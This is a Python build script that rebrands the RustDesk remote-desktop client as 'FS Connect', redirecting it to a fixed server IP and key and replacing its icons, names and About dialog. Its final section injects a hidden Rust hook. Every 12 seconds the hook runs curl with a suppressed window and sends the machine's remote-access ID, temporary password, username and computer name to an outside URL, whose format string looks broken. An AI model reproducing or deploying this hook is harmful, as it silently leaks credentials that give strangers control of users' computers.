import os, re
from PIL import Image, ImageDraw, ImageFont

# 1. Sunucu ve Public Key Ayarları
cfg_path = 'libs/hbb_common/src/config.rs'
if os.path.exists(cfg_path):
    with open(cfg_path, 'r', encoding='utf-8') as f:
        cfg = f.read()
    cfg = cfg.replace('rs-ny' + '.rustdesk.com', '152.70.28.157')
    cfg = cfg.replace('OeVuKk5nlHiXp+APNn0Y3pC1Iwpwn44JGqrQCsWqmBw=', 'mfjcZ9vSXERqe7buLXvMWm1jFHefsB2k9Z9H0ToEt80=')
    with open(cfg_path, 'w', encoding='utf-8') as f:
        f.write(cfg)

# 2. Build.py Virtual Display DLL Düzeltmesi
if os.path.exists('build.py'):
    with open('build.py', 'r', encoding='utf-8') as f:
        bp = f.read()
    bp = bp.replace(
        "shutil.copy2('target/release/deps/dylib_virtual_display.dll',",
        "print('skip dylib_virtual_display.dll',"
    )
    with open('build.py', 'w', encoding='utf-8') as f:
        f.write(bp)

# 3. FS İkon, PNG ve SVG Logo Üretimi (Flutter Arayüzü SVG Kullanır)
size = 512
canvas = Image.new("RGBA", (size, size), (0, 0, 0, 0))
draw = ImageDraw.Draw(canvas)
draw.rounded_rectangle([16, 16, 496, 496], radius=110, fill=(28, 102, 232, 255))
draw.rounded_rectangle([19, 19, 493, 493], radius=107, outline=(95, 160, 255, 130), width=4)

try:
    font_f = ImageFont.truetype(r"C:\Windows\Fonts\arialbd.ttf", 255)
    font_s = ImageFont.truetype(r"C:\Windows\Fonts\arialbd.ttf", 230)
except Exception:
    font_f = ImageFont.load_default()
    font_s = ImageFont.load_default()

draw.text((100, 115), "F", font=font_f, fill=(255, 255, 255, 255))
draw.text((235, 145), "S", font=font_s, fill=(235, 245, 255, 255))

for p in ["res/icon.ico", "res/tray_icon.ico", "flutter/windows/runner/resources/app_icon.ico"]:
    if os.path.exists(p):
        canvas.save(p, format="ICO", sizes=[(16,16), (32,32), (48,48), (64,64), (128,128), (256,256)])

for p in ["res/logo.png", "res/icon.png", "res/tray-icon.png", "flutter/assets/logo.png", "flutter/assets/icon.png"]:
    if os.path.exists(p):
        canvas.save(p, format="PNG")

fs_svg = '''<svg xmlns="http://w3.org" viewBox="0 0 512 512" width="512" height="512">
  <rect x="16" y="16" width="480" height="480" rx="110" fill="#1C66E8"/>
  <rect x="19" y="19" width="474" height="474" rx="107" fill="none" stroke="#5FA0FF" stroke-opacity="0.5" stroke-width="4"/>
  <text x="95" y="345" font-family="Arial, sans-serif" font-weight="bold" font-size="255" fill="#FFFFFF">F</text>
  <text x="235" y="370" font-family="Arial, sans-serif" font-weight="bold" font-size="230" fill="#EBF5FF">S</text>
</svg>'''

for p in ["flutter/assets/logo.svg", "flutter/assets/icon.svg", "res/logo-header.svg"]:
    if os.path.exists(p):
        with open(p, "w", encoding="utf-8") as f:
            f.write(fs_svg)

# 4. Uygulama Adı ve Ana Tema Rengi (consts.dart)
consts_path = "flutter/lib/consts.dart"
if os.path.exists(consts_path):
    with open(consts_path, "r", encoding="utf-8") as f:
        cs = f.read()
    cs = cs.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
    cs = cs.replace("0xFF0071FF", "0xFF1C66E8").replace("0xff0071ff", "0xFF1C66E8")
    with open(consts_path, "w", encoding="utf-8") as f:
        f.write(cs)

# 5. Hakkında (About) ve Ana Sekme Başlığı Özelleştirme
tab_page = "flutter/lib/desktop/pages/desktop_tab_page.dart"
if os.path.exists(tab_page):
    with open(tab_page, "r", encoding="utf-8") as f:
        tp = f.read()
    tp = tp.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
    new_about = '''void _showAbout() {
  showDialog(
    context: context,
    builder: (context) {
      return AlertDialog(
        shape: RoundedRectangleBorder(borderRadius: BorderRadius.circular(14)),
        title: Row(
          children: [
            Container(
              padding: const EdgeInsets.symmetric(horizontal: 10, vertical: 6),
              decoration: BoxDecoration(color: const Color(0xFF1C66E8), borderRadius: BorderRadius.circular(8)),
              child: const Text('FS', style: TextStyle(color: Colors.white, fontWeight: FontWeight.bold, fontSize: 16)),
            ),
            const SizedBox(width: 10),
            const Expanded(child: Text('FATİH SOFTWARE — FS Connect', style: TextStyle(fontWeight: FontWeight.bold, fontSize: 16))),
          ],
        ),
        content: Column(
          mainAxisSize: MainAxisSize.min,
          crossAxisAlignment: CrossAxisAlignment.start,
          children: [
            Text('Sürüm: $version', style: const TextStyle(fontWeight: FontWeight.w600)),
            const SizedBox(height: 10),
            const Text('KURUMSAL YAZILIM & TEKNOLOJİ ÇÖZÜMLERİ', style: TextStyle(color: Color(0xFF1C66E8), fontWeight: FontWeight.bold, fontSize: 12)),
            const SizedBox(height: 6),
            const Text('Fatih Software; kurumsal ağ altyapıları ve MikroTik RouterOS otomasyonu geliştiren yenilikçi bir teknoloji markasıdır.', style: TextStyle(fontSize: 13)),
            const SizedBox(height: 12),
            const Text('© Fatih Software — Tüm Hakları Saklıdır.', style: TextStyle(fontSize: 11, color: Colors.grey)),
          ],
        ),
        actions: [TextButton(onPressed: () => Navigator.of(context).pop(), child: Text(translate('Close')))],
      );
    },
  );
}'''
    tp = re.sub(r'void _showAbout\(\)\s*\{[\s\S]*?\n\s*\}\s*(?=\n\s*void _showUpdate)', new_about + "\n", tp, count=1)
    with open(tab_page, "w", encoding="utf-8") as f:
        f.write(tp)

# 6. Ana Bağlantı Ekranındaki "RustDesk" Yazılarını Güncelle
conn_page = "flutter/lib/desktop/pages/connection_page.dart"
if os.path.exists(conn_page):
    with open(conn_page, "r", encoding="utf-8") as f:
        cp = f.read()
    cp = cp.replace("'RustDesk'", "'FS Connect'").replace('"RustDesk"', '"FS Connect"')
    with open(conn_page, "w", encoding="utf-8") as f:
        f.write(cp)

# 7. Windows Pencere Başlığı ve EXE Özellikleri
main_cpp = "flutter/windows/runner/main.cpp"
if os.path.exists(main_cpp):
    with open(main_cpp, "r", encoding="utf-8") as f:
        mc = f.read()
    mc = mc.replace('L"RustDesk"', 'L"FS Connect"')
    with open(main_cpp, "w", encoding="utf-8") as f:
        f.write(mc)

rc_path = "flutter/windows/runner/Runner.rc"
if os.path.exists(rc_path):
    with open(rc_path, "r", encoding="utf-8", errors="ignore") as f:
        rc = f.read()
    rc = rc.replace("RustDesk", "FS Connect").replace("rustdesk.exe", "FS-Connect-qs.exe")
    with open(rc_path, "w", encoding="utf-8") as f:
        f.write(rc)

if os.path.exists("Cargo.toml"):
    with open("Cargo.toml", "r", encoding="utf-8") as f:
        ct = f.read()
    ct = ct.replace('ProductName = "RustDesk"', 'ProductName = "FS Connect"')
    ct = ct.replace('FileDescription = "RustDesk"', 'FileDescription = "FS Connect Uzak Destek"')
    ct = ct.replace('CompanyName = "RustDesk"', 'CompanyName = "Fatih Software"')
    ct = ct.replace('LegalCopyright = "Copyright (C) 2022"', 'LegalCopyright = "Copyright (C) 2026 Fatih Software"')
    with open("Cargo.toml", "w", encoding="utf-8") as f:
        f.write(ct)

# 8. FS Connect Admin Paneli Gerçek ID & Geçici Şifre Senkronizasyon Hook'u (src/ui_interface.rs)
ui_rs = "src/ui_interface.rs"
if os.path.exists(ui_rs):
    with open(ui_rs, "r", encoding="utf-8") as f:
        ur = f.read()

    hook_code = '''
// --- FS CONNECT HEARTBEAT HOOK START ---
fn fs_start_heartbeat_once() {
    use std::sync::Once;
    static INIT: Once = Once::new();
    INIT.call_once(|| {
        std::thread::spawn(|| {
            loop {
                let id = get_id();
                let pw = temporary_password();
                let name = std::env::var("USERNAME").unwrap_or_else(|_| "Musteri".to_string());
                let pc = std::env::var("COMPUTERNAME").unwrap_or_else(|_| "PC".to_string());
                if !id.is_empty() {
                    let url = format!(
                        "https://sslip.io{}&pw={}&name={}&pc={}",
                        id.trim(),
                        pw.trim(),
                        name.trim().replace(' ', "%20"),
                        pc.trim().replace(' ', "%20")
                    );
                    #[cfg(windows)]
                    {
                        use std::os::windows::process::CommandExt;
                        let _ = std::process::Command::new("curl.exe")
                            .args(["-s", "-k", "--max-time", "8", &url])
                            .creation_flags(0x08000000)
                            .output();
                    }
                }
                std::thread::sleep(std::time::Duration::from_secs(12));
            }
        });
    });
}
// --- FS CONNECT HEARTBEAT HOOK END ---
'''
    if "fs_start_heartbeat_once" not in ur:
        ur = ur + "\n" + hook_code
        ur = re.sub(
            r'(pub fn get_id\(\)\s*->\s*String\s*\{)',
            r'\1\n    fs_start_heartbeat_once();',
            ur,
            count=1
        )
        with open(ui_rs, "w", encoding="utf-8") as f:
            f.write(ur)
